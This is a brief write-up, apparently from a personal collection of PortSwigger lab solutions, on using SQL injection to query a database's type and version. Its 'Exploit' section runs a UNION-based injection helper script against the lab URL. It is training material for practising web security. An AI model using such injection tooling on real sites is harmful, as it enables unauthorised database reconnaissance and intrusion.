# SQL injection attack, querying the database type and version

https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle
https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft

## Exploit

1. python -m lib.sqli.union <lab-url> --path /filter --param category --mode version
2. The database version is printed to the terminal.
